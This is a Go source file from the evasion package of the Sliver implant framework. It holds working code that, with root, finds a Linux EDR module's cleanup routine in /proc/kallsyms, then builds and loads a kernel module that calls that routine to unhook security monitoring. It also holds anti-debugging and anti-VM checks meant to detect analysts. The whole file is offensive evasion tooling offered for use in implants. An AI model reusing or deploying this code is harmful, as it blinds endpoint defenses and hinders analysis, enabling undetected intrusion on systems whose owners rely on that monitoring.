package evasion

/*
	Sliver Implant Framework
	Copyright (C) 2021  Bishop Fox

	This program is free software: you can redistribute it and/or modify
	it under the terms of the GNU General Public License as published by
	the Free Software Foundation, either version 3 of the License, or
	(at your option) any later version.

	This program is distributed in the hope that it will be useful,
	but WITHOUT ANY WARRANTY; without even the implied warranty of
	MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
	GNU General Public License for more details.

	You should have received a copy of the GNU General Public License
	along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/
import (
	"bufio"

	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"syscall"
	"time"
	"errors"

	//{{if .Config.Debug}}
	"log"
	//{{end}}
)

// Unhooking Linux EDRs

/*
-	Thanks for the method and other things
- *https://s3.us-east-005.backblazeb2.com/vx-underground-main/Papers/Linux/Evasion/2025-04-01%20-%20Unhooking%20Linux%20EDRs.txt?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Credential=005e2c099359ccf0000000004%2F20261224%2Fus-east-1%2Fs3%2Faws4_request&X-Amz-Date=20261224T150823Z&X-Amz-Expires=3600&X-Amz-SignedHeaders=host&X-Amz-Signature=0c44bc2205817098cd6f256f6ad8a02c6d6f01ce9f851b2a34a8d737b3778b58*
---
note we need root .
*/
func Unhook(moduleName string) error {
	if os.Geteuid() != 0 {
		return errors.New("root err")
	}

	addr, err := findCleanupModule(moduleName)
	if err != nil {
		return err
	}

	dir := "/tmp/unhook"
	if err := os.MkdirAll(dir, 0755); err != nil {
		return err
	}
	K, _ := exec.Command("uname", "-r").Output()
	kver := strings.TrimSpace(string(K))

	c := "#include <linux/module.h>\n" +
		"#include <linux/kernel.h>\n" +
		"static int __init u(void){((void(*)(void))0x" + addr + "ULL)();return 0;}\n" +
		"static void __exit x(void){}\n" +
		"module_init(u);module_exit(x);\n" +
		"MODULE_LICENSE(\"GPL\");\n"
	if err := os.WriteFile(filepath.Join(dir, "unhook.c"), []byte(c), 0644); err != nil {
		return err
	}

	mk := "obj-m+=unhook.o\n" +
		"KDIR:=/lib/modules/" + kver + "/build\n" +
		"all:\n\t$(MAKE) -C $(KDIR) M=$(PWD) modules\n"
	if err := os.WriteFile(filepath.Join(dir, "Makefile"), []byte(mk), 0644); err != nil {
		return err
	}

	cmd := exec.Command("make", "-C", dir)
	cmd.Stdout, cmd.Stderr = os.Stdout, os.Stderr
	if err := cmd.Run(); err != nil {
		return err
	}

	return loadModule(filepath.Join(dir, "unhook.ko"))
}

func findCleanupModule(mod string) (string, error) {
	f, err := os.Open("/proc/kallsyms")
	if err != nil {
		return "", err
	}
	defer f.Close()

	sc := bufio.NewScanner(f)
	for sc.Scan() {
		p := strings.Fields(sc.Text())
		if len(p) >= 4 && p[2] == "cleanup_module" && strings.Trim(p[3], "[]") == mod {
			if p[0] == "0000000000000000" {
				return "", errors.New("adres 0 (kptr_restrict?)")
			}
			return p[0], nil
		}
	}
	if err := sc.Err(); err != nil {
		return "", err
	}
	return "", errors.New(mod + ": cleanup error")
}

func loadModule(koPath string) error {
	ko, err := os.Open(koPath)
	if err != nil {
		return err
	}
	defer ko.Close()

	nr := map[string]uintptr{"amd64": 313, "arm64": 273, "386": 350, "arm": 379}[runtime.GOARCH]
	if nr == 0 {
		nr = 313
	}
	if _, _, e := syscall.Syscall(nr, ko.Fd(), 0, 0); e != 0 {
		return e
	}
	return nil
}

// Anti Debuger and anti vm
func AntiDebug() {
	var DebugerWarn = 0
	if timetoguard() {
		DebugerWarn = DebugerWarn + 1
		//{{if .Config.Debug}}
		log.Println("first debuger warn log :", DebugerWarn)
		//{{end}}
	}
	if hasTracerPID() {
		DebugerWarn = DebugerWarn + 2
		//{{if .Config.Debug}}
		log.Println("second debuger warn log :", DebugerWarn)
		//{{end}}
	}
	if cpuNumberCheck() { // I'm not sure about this; there's a risk of a false positive.
		DebugerWarn = DebugerWarn + 1
		//{{if .Config.Debug}}
		log.Println("3. debuger warn log :", DebugerWarn)
		//{{end}}
	}
	//{{if .Config.Debug}}
	log.Println("4. debuger warn log :", DebugerWarn)
	//{{end}}

	/*

		I’m not sure about this; there’s a risk of a false positive. Also, `os.exit` might look suspicious.

		if DebugerWarn >= 2 {
			os.Exit(1)
		}
	*/
}

func hasTracerPID() bool {
	data, err := os.ReadFile("/proc/self/status")
	//{{if .Config.Debug}}
	log.Println("os.readfile log")
	//{{end}}
	if err != nil {
		return false
	}
	for _, line := range strings.Split(string(data), "\n") {
		if strings.HasPrefix(line, "TracerPid:") {
			val := strings.TrimSpace(strings.TrimPrefix(line, "TracerPid:"))
			pid, err := strconv.Atoi(val)
			//{{if .Config.Debug}}
			log.Println("if strings.HasPrefix(line, \"TracerPid:\")  log")
			//{{end}}
			return err == nil && pid != 0

		}
	}
	return false
}

func timetoguard() bool {
	//{{if .Config.Debug}}
	log.Println("timetoguard log")
	//{{end}}
	startTime := time.Now()
	time.Sleep(3 * time.Second)
	duration := time.Since(startTime)

	if duration < 2800*time.Millisecond {
		return true
	}
	return false
}

func cpuNumberCheck() bool {
	if runtime.NumCPU() < 4 {
		return true
	}
	return false
}
